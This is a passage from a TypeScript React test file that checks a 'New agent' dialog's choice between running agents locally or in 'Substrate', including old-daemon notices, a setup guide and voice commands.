    expect(await screen.findByRole("button", { name: "Finish" })).toBeDisabled();
    expect(screen.getByRole("button", { name: "Save without testing" })).toBeEnabled();
    fireEvent.click(screen.getByRole("button", { name: "Test connection" }));
    await waitFor(() => expect(screen.getByRole("button", { name: "Finish" })).toBeEnabled());
    fireEvent.click(screen.getByRole("button", { name: "Finish" }));
    await waitFor(() => expect(screen.getByTestId("new-agent-run-in-substrate")).toHaveAttribute("aria-pressed", "true"));
    expect(screen.getByTestId("new-agent-run-in")).toHaveTextContent("(this deck's default)");
    expect(runtime.runAction).not.toHaveBeenCalled();
  });

  /// Scenario: Open New agent after this deck has chosen Substrate as its default. Substrate is already pressed and identified as this deck's default; starting without touching Run in starts there.
  it("substrate/setup/002: preselects the deck default and starts there", async () => {
    const options = { ...structuredClone(DECK_OPTIONS), substrate: true, defaultRunsIn: "substrate" as const };
    const runtime = fakeRuntime({ newAgentOptions: vi.fn(async () => options) });
    renderDialog(runtime);
    await reachForm();
    expect(await screen.findByTestId("new-agent-run-in-substrate")).toHaveAttribute("aria-pressed", "true");
    expect(screen.getByTestId("new-agent-run-in")).toHaveTextContent("(this deck's default)");
    fireEvent.submit(screen.getByTestId("new-agent-form"));
    await waitFor(() => expect(runtime.runAction).toHaveBeenCalledWith(expect.objectContaining({ type: "start_agent", runsIn: "substrate" })));
  });

  /* PRD #2662 M5c — the daemon crate's two sentences (`SUBSTRATE_DAEMON_TOO_OLD`, `SUBSTRATE_ROLES_RUN_LOCALLY`), as the desktop's options carry them. */
  const TOO_OLD = "This deck's daemon is too old for Substrate. Upgrade it to run agents in Substrate.";
  const ROLES_LOCAL = "This deck's daemon is too old for Substrate, so roles set to run in Substrate will run on the deck's own machine. Upgrade the daemon to run them in Substrate.";
  const loopProject = () => vi.fn(async (): Promise<NewAgentOrchestrations> => ({ kind: "project", path: "/home/dev/Alpha-project", displayPath: "/home/dev/Alpha-project", displayName: "Alpha-project", orchestrations: [{ name: "loop", displayName: "loop", default: true, roles: [{ name: "planner", displayName: "planner", start: true }] }] }));
  const intoProject = async () => {
    await currentPath("/home/dev");
    fireEvent.keyDown(directoryList(), { key: "Enter" });
    await currentPath("/home/dev/Alpha-project");
    fireEvent.keyDown(directoryList(), { key: "Enter" });
  };

  /** Scenario: Open New agent on a deck whose daemon predates Substrate and keep No mode. The form says the daemon is too old for Substrate where Run in would be, offers no Run in row, and the start carries no placement. */
  it("substrate/setup/002: says a plain agent cannot run in Substrate on an old daemon", async () => {
    const runtime = fakeRuntime({ newAgentOptions: vi.fn(async () => ({ ...structuredClone(DECK_OPTIONS), substrateNotice: TOO_OLD, substrateRolesNotice: ROLES_LOCAL })), newAgentOrchestrations: loopProject() });
    renderDialog(runtime);
    await intoProject();
    expect(await screen.findByTestId("new-agent-substrate-notice")).toHaveTextContent(TOO_OLD);
    expect(screen.queryByTestId("new-agent-substrate-roles-notice")).toBeNull();
    expect(screen.queryByTestId("new-agent-run-in")).toBeNull();
    fireEvent.submit(screen.getByTestId("new-agent-form"));
    await waitFor(() => expect(runtime.runAction).toHaveBeenCalledWith(expect.objectContaining({ runsIn: "local" })));
  });

  /** Scenario: On the same old deck choose an orchestration in Mode. The form swaps to the sentence that roles set to run in Substrate will run on the deck's own machine; choosing No mode again brings the plain sentence back. */
  it("substrate/setup/002: says an orchestration's Substrate roles run locally on an old daemon", async () => {
    const runtime = fakeRuntime({ newAgentOptions: vi.fn(async () => ({ ...structuredClone(DECK_OPTIONS), substrateNotice: TOO_OLD, substrateRolesNotice: ROLES_LOCAL })), newAgentOrchestrations: loopProject() });
    renderDialog(runtime);
    await intoProject();
    fireEvent.click(await screen.findByTestId("new-agent-mode-orch:loop"));
    expect(await screen.findByTestId("new-agent-substrate-roles-notice")).toHaveTextContent(ROLES_LOCAL);
    expect(screen.queryByTestId("new-agent-substrate-notice")).toBeNull();
    fireEvent.click(screen.getByTestId("new-agent-mode-none"));
    expect(await screen.findByTestId("new-agent-substrate-notice")).toHaveTextContent(TOO_OLD);
  });

  /** Scenario: On a current deck (its options carry neither sentence), with No mode and then an orchestration chosen, neither old-daemon sentence is shown. */
  it("substrate/setup/002: says nothing about an old daemon on a current deck", async () => {
    const runtime = fakeRuntime({ newAgentOptions: substrate(), newAgentOrchestrations: loopProject() });
    renderDialog(runtime);
    await intoProject();
    expect(await screen.findByTestId("new-agent-run-in")).toBeVisible();
    expect(screen.queryByTestId("new-agent-substrate-notice")).toBeNull();
    fireEvent.click(await screen.findByTestId("new-agent-mode-orch:loop"));
    expect(screen.queryByTestId("new-agent-substrate-roles-notice")).toBeNull();
  });

  /** Scenario: Open Set up Substrate from New agent's Run in and press Leave on the first step. The guide closes, New agent is still open with Local chosen, the deck's options are read again, and nothing was saved or started. */
  it("substrate/setup/002: leaving the guide returns to the form with nothing saved", async () => {
    const api = fixtureSubstrateApi();
    const set = vi.spyOn(api, "set");
    const options = vi.fn(async () => ({ ...structuredClone(DECK_OPTIONS), substrateSetup: { state: "not-set-up" } }));
    const runtime = { ...fakeRuntime({ newAgentOptions: options }), substrate: api };
    renderDialog(runtime);
    await reachForm();
    fireEvent.click(await screen.findByRole("button", { name: /Set up Substrate…/ }));
    expect(await screen.findByText("Cluster", { exact: true })).toBeVisible();
    const calls = options.mock.calls.length;
    fireEvent.click(screen.getByRole("button", { name: "Leave" }));
    await waitFor(() => expect(screen.queryByTestId("substrate-setup")).toBeNull());
    await waitFor(() => expect(options.mock.calls.length).toBeGreaterThan(calls));
    expect(screen.getByTestId("new-agent-run-in-local")).toHaveAttribute("aria-pressed", "true");
    expect(set).not.toHaveBeenCalled();
    expect(runtime.runAction).not.toHaveBeenCalled();
  });

  /** Scenario: Open Set up Substrate from New agent and say "start it" while the guide covers the form. Nothing starts and the answer says the guide is open (review finding r4927408252). */
  it("refuses a spoken start while the Set up Substrate guide is open", async () => {
    const api = fixtureSubstrateApi();
    const options = vi.fn(async () => ({ ...structuredClone(DECK_OPTIONS), substrateSetup: { state: "not-set-up" } }));
    const runtime = { ...fakeRuntime({ newAgentOptions: options }), substrate: api };
    const voice: NewAgentVoiceChannel = { current: undefined };
    render(<NewAgentDialog runtime={runtime} onClose={vi.fn()} onAppeared={vi.fn()} onNotAppeared={vi.fn()} voice={voice} />);
    await reachForm();
    fireEvent.click(await screen.findByRole("button", { name: /Set up Substrate…/ }));
    expect(await screen.findByText("Cluster", { exact: true })).toBeVisible();

    let answer: string | undefined;
    act(() => { answer = voice.current?.startNewAgent({ deckId: "", agentId: "", from: "overview" }); });

    expect(answer).toBe(START_GUIDE_OPEN);
    expect(screen.getByTestId("new-agent-start")).toBeDisabled();
    expect(runtime.runAction).not.toHaveBeenCalled();
  });

  /** Scenario: Leave the Set up Substrate guide while the deck's options, read again, have not answered. Start is disabled and a submit or a spoken start starts nothing; once the deck answers that it offers Substrate as its default, Start starts the agent there (review finding r4927408252). */
  it("starts nothing until the deck's options are read again after the guide", async () => {
    const api = fixtureSubstrateApi();
    let answerAgain: ((options: NewAgentOptions) => void) | undefined;
    const notSetUp = { ...structuredClone(DECK_OPTIONS), substrateSetup: { state: "not-set-up" as const } };
    const options = vi.fn(async (): Promise<NewAgentOptions> => notSetUp);
    const runtime = { ...fakeRuntime({ newAgentOptions: options }), substrate: api };
    const voice: NewAgentVoiceChannel = { current: undefined };
    render(<NewAgentDialog runtime={runtime} onClose={vi.fn()} onAppeared={vi.fn()} onNotAppeared={vi.fn()} voice={voice} />);
    await reachForm();
    fireEvent.click(await screen.findByRole("button", { name: /Set up Substrate…/ }));
    expect(await screen.findByText("Cluster", { exact: true })).toBeVisible();
    options.mockImplementationOnce(() => new Promise((resolve) => { answerAgain = resolve; }));
    fireEvent.click(screen.getByRole("button", { name: "Leave" }));
    await waitFor(() => expect(screen.queryByTestId("substrate-setup")).toBeNull());
    await waitFor(() => expect(answerAgain).toBeDefined());

    expect(screen.getByTestId("new-agent-start")).toBeDisabled();
    fireEvent.submit(screen.getByTestId("new-agent-form"));
    let answer: string | undefined;
    act(() => { answer = voice.current?.startNewAgent({ deckId: "", agentId: "", from: "overview" }); });
    expect(answer).toBe(START_OPTIONS_PENDING);
    expect(runtime.runAction).not.toHaveBeenCalled();

    await act(async () => { answerAgain?.({ ...structuredClone(DECK_OPTIONS), substrate: true, defaultRunsIn: "substrate" }); });
    await waitFor(() => expect(screen.getByTestId("new-agent-start")).toBeEnabled());
    expect(screen.getByTestId("new-agent-run-in-substrate")).toHaveAttribute("aria-pressed", "true");
    fireEvent.submit(screen.getByTestId("new-agent-form"));
    await waitFor(() => expect(runtime.runAction).toHaveBeenCalledWith(expect.objectContaining({ type: "start_agent", runsIn: "substrate" })));
  });

  /** Scenario: a deck that offers neither Substrate nor the additive setup state shows no Run in row or setup guide, and the start carries no placement. */
  it("shows no Run in row for a deck that does not offer Substrate", async () => {
    const runtime = fakeRuntime();
    renderDialog(runtime);
    await reachForm();
    await waitFor(() => expect(runtime.newAgentOptions).toHaveBeenCalled());
    expect(screen.queryByTestId("new-agent-run-in")).toBeNull();
    expect(screen.queryByRole("button", { name: /Set up Substrate/ })).toBeNull();
    fireEvent.submit(screen.getByTestId("new-agent-form"));
    await waitFor(() => expect(runtime.runAction).toHaveBeenCalledTimes(1));
    expect(runtime.runAction).toHaveBeenCalledWith(expect.objectContaining({ runsIn: "local" }));
  });

  /** Scenario: on a deck that offers Substrate, the row reads Local then Substrate with Local chosen; choosing Substrate starts the agent there. */
  it("starts the agent in Substrate when the row says so", async () => {
    const runtime = fakeRuntime({ newAgentOptions: substrate() });
    renderDialog(runtime);
    await reachForm();
    const row = await screen.findByTestId("new-agent-run-in");
    expect(within(row).getAllByRole("button").map((b) => b.textContent)).toEqual(["Local", "Substrate"]);
    expect(screen.getByTestId("new-agent-run-in-local")).toHaveAttribute("aria-pressed", "true");

    fireEvent.click(screen.getByTestId("new-agent-run-in-substrate"));
    expect(screen.getByTestId("new-agent-run-in-substrate")).toHaveAttribute("aria-pressed", "true");
    fireEvent.submit(screen.getByTestId("new-agent-form"));
    await waitFor(() => expect(runtime.runAction).toHaveBeenCalledTimes(1));
    expect(runtime.runAction).toHaveBeenCalledWith(expect.objectContaining({ type: "start_agent", deckId: LOCAL, runsIn: "substrate" }));
  });

  /** Scenario: on a project with uncommitted changes, the form says nothing about them while Local is chosen; choosing Substrate asks the deck about that directory and shows that they stay on its machine, and going back to Local hides it. */
  it("substrate/work/004: says what an agent in Substrate does not get of the project", async () => {
    const note = "Uncommitted changes stay on this machine (2 files)";
    const projectNote = vi.fn(async (_deckId: string, _path: string): Promise<string | undefined> => note);
    renderDialog({ ...fakeRuntime({ newAgentOptions: substrate() }), projectNote });
    await reachForm();
    await screen.findByTestId("new-agent-run-in");
    expect(projectNote).not.toHaveBeenCalled();
    fireEvent.click(screen.getByTestId("new-agent-run-in-substrate"));
    expect(await screen.findByTestId("new-agent-project-note")).toHaveTextContent(note);
    expect(projectNote).toHaveBeenCalledExactlyOnceWith(LOCAL, expect.stringMatching(/^\//));
    fireEvent.click(screen.getByTestId("new-agent-run-in-local"));
    expect(screen.queryByTestId("new-agent-project-note")).toBeNull();
  });

  /** Scenario: "run in substrate" and "run locally" choose the chips by voice; with no Substrate offered, the voice command says so and changes nothing. */
  it("chooses Run in by voice, and refuses when the row is not offered", async () => {
    const runtime = fakeRuntime({ newAgentOptions: substrate() });
    const voice: NewAgentVoiceChannel = { current: undefined };
    render(<NewAgentDialog runtime={runtime} onClose={vi.fn()} onAppeared={vi.fn()} onNotAppeared={vi.fn()} voice={voice} />);
    await reachForm();
    await screen.findByTestId("new-agent-run-in");
    const target = { deckId: "", agentId: "", from: "overview" as const, declaredForm: { deckId: LOCAL, path: "/home/dev/beta/leaf" } };

    act(() => { expect(voice.current?.runNewAgentInSubstrate(target)).toBeUndefined(); });
    expect(screen.getByTestId("new-agent-run-in-substrate")).toHaveAttribute("aria-pressed", "true");
    act(() => { expect(voice.current?.runNewAgentLocally(target)).toBeUndefined(); });
    expect(screen.getByTestId("new-agent-run-in-local")).toHaveAttribute("aria-pressed", "true");

    cleanup();
    const plain = fakeRuntime();
    render(<NewAgentDialog runtime={plain} onClose={vi.fn()} onAppeared={vi.fn()} onNotAppeared={vi.fn()} voice={voice} />);
    await reachForm();
    await waitFor(() => expect(plain.newAgentOptions).toHaveBeenCalled());
    let answer: string | undefined;
    act(() => { answer = voice.current?.runNewAgentInSubstrate(target); });
    expect(answer).toBe(RUN_IN_NOT_OFFERED);
  });

  /** Scenario: the two voice actions are registry entries reachable by voice. */
  it("registers both voice actions", () => {
    expect(VOICE_ACTIONS.runNewAgentInSubstrate.voice).toBe(true);
    expect(VOICE_ACTIONS.runNewAgentLocally.voice).toBe(true);
  });
});
